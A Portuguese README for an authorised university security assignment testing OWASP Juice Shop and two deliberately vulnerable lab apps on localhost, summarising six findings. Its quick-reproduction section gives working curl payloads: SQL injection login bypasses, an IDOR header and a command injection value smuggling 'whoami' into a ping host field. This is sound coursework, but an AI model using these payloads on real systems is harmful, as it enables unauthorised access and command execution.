# Trabalho Final — Segurança em Computação 2026/2 (modalidade Geral)

Teste de segurança em dois sistemas propositalmente vulneráveis, feito em laboratório local.

- **Aluno:** Mateus Damaceno Schineider — trabalho individual (autorizado pelo professor)
- **GROUP_ID:** 2026230176
- **Disciplina:** Segurança em Computação 2026/2 — Prof. Rodolfo da Silva Villaça (UFES/PPGI)
- **Relatório:** [`relatorio.md`](relatorio.md)
- **Vídeo (≤5 min):** _[colar o link aqui depois de gravar — YouTube não listado ou Google Drive]_

**Uso de IA:** não rodei o agente autônomo CAI. Usei um assistente de IA hospedado (Claude,
pelo Claude Code) como apoio para ler o código, levantar hipóteses e organizar scripts e texto;
por isso o processo não foi 100% local. Todo achado foi reproduzido por mim com `curl` antes de
entrar no relatório. Detalhes e limites na Seção 5 do relatório.

## Escopo

Dois sistemas, em três contêineres locais publicados apenas em `127.0.0.1`:

| Alvo | Porta | Observação |
|---|---|---|
| OWASP Juice Shop | 3000 | sistema (i) do trabalho |
| SecNote | 4000 | sistema (ii): aplicação do professor |
| NetCheck | 4001 | sistema (ii): aplicação do professor |

Só estes alvos foram testados. Testar qualquer outro está fora do escopo e pode
configurar crime (Art. 154-A do Código Penal).

## Achados

| ID | Sistema | Falha | CWE / OWASP | Severidade |
|---|---|---|---|---|
| JS-01 | Juice Shop | Bypass de login por SQL injection | CWE-89 / A03 | Crítica |
| JS-02 | Juice Shop | Documento confidencial em `/ftp` | CWE-552 / A01 | Média |
| SEC-01 | SecNote | SQL injection no login | CWE-89 / A03 | Crítica |
| SEC-02 | SecNote | IDOR em `/api/notes` (expõe a FLAG) | CWE-639 / A01 | Alta |
| NET-01 | NetCheck | OS command injection em `/api/ping` (root) | CWE-78 / A03 | Crítica |
| NET-02 | NetCheck | `/api/status` interno sem autenticação | CWE-200 / A01 | Média |

A análise, a classificação e os passos de cada achado estão no relatório. As saídas `curl`
completas, com data e hora (03/12/2026), estão em [`logs/`](logs/). Os scripts gravam em
`evidencias/` com o nome longo (ex.: `secnote_01_sqli_login.txt`); em `logs/` estão os mesmos
arquivos com o nome curto que o relatório cita (ex.: `secnote_01.txt`).

## Como reproduzir

Requisitos: Docker e Docker Compose v2 (`docker compose version`). Os alvos sobem no Linux
(nativo, VM ou WSL2) e também no macOS com Docker Desktop.

```bash
# 1. baixa e extrai o lab-kit do professor em ./lab-kit e cria o .env
bash scripts/00_setup_ambiente.sh

# 2. confirme o GROUP_ID no .env gerado
#    (edite lab-kit/.env e deixe GROUP_ID=2026230176)

# 3. sobe os três alvos
cd lab-kit && docker compose up -d --build && docker compose ps && cd ..

# 4. checa que estão de pé e roda os testes (geram os logs em evidencias/)
bash scripts/01_check_alvos.sh
bash scripts/secnote_01_sqli_login.sh
bash scripts/secnote_02_idor_notes.sh
bash scripts/netcheck_01_cmd_injection.sh
bash scripts/netcheck_02_status_exposto.sh
bash scripts/juice_01_sqli_login.sh
bash scripts/juice_02_broken_access.sh
```

O lab-kit (código das aplicações do professor) **não** acompanha este repositório: o
`scripts/00_setup_ambiente.sh` o baixa do repositório oficial da disciplina
(`lprm-ufes/segcomp2026-tf`). Para resetar um alvo ao estado inicial:
`cd lab-kit && docker compose up -d --build --force-recreate`.

## Reprodução rápida (sem os scripts)

Com os alvos de pé:

```bash
# JS-01 — login admin por SQLi no Juice Shop
curl -s -X POST http://127.0.0.1:3000/rest/user/login -H 'Content-Type: application/json' -d '{"email":"'"'"' OR 1=1--","password":"x"}'

# JS-02 — documento confidencial servido sem login
curl -s http://127.0.0.1:3000/ftp/acquisitions.md

# SEC-01 — vira admin no SecNote
curl -s -X POST http://127.0.0.1:4000/api/login -H 'Content-Type: application/json' -d '{"username":"admin'"'"'--","password":"x"}'

# SEC-02 — IDOR entrega a FLAG
curl -s http://127.0.0.1:4000/api/notes -H 'x-user-id: 3'

# NET-01 — command injection: roda whoami e volta root
curl -s -X POST http://127.0.0.1:4001/api/ping -H 'Content-Type: application/json' -d '{"host":"127.0.0.1; whoami"}'

# NET-02 — endpoint interno responde sem autenticação
curl -s http://127.0.0.1:4001/api/status
```

## Estrutura

```
relatorio.md        relatório final (execução, evidências e achados)
scripts/            scripts de setup, checagem e reprodução dos 6 achados
logs/               saídas curl completas (evidências, com data/hora)
```

A pasta `logs/` é o conteúdo dos anexos do relatório (o `.zip` pedido no enunciado): são os
logs brutos das sete execuções de 03/12/2026, sem edição.

## Observações de segurança

- Portas só em `127.0.0.1`; o compose não expõe nada na rede.
- Nenhuma chave de API, `.env` ou segredo foi incluído neste repositório, no relatório ou no vídeo.
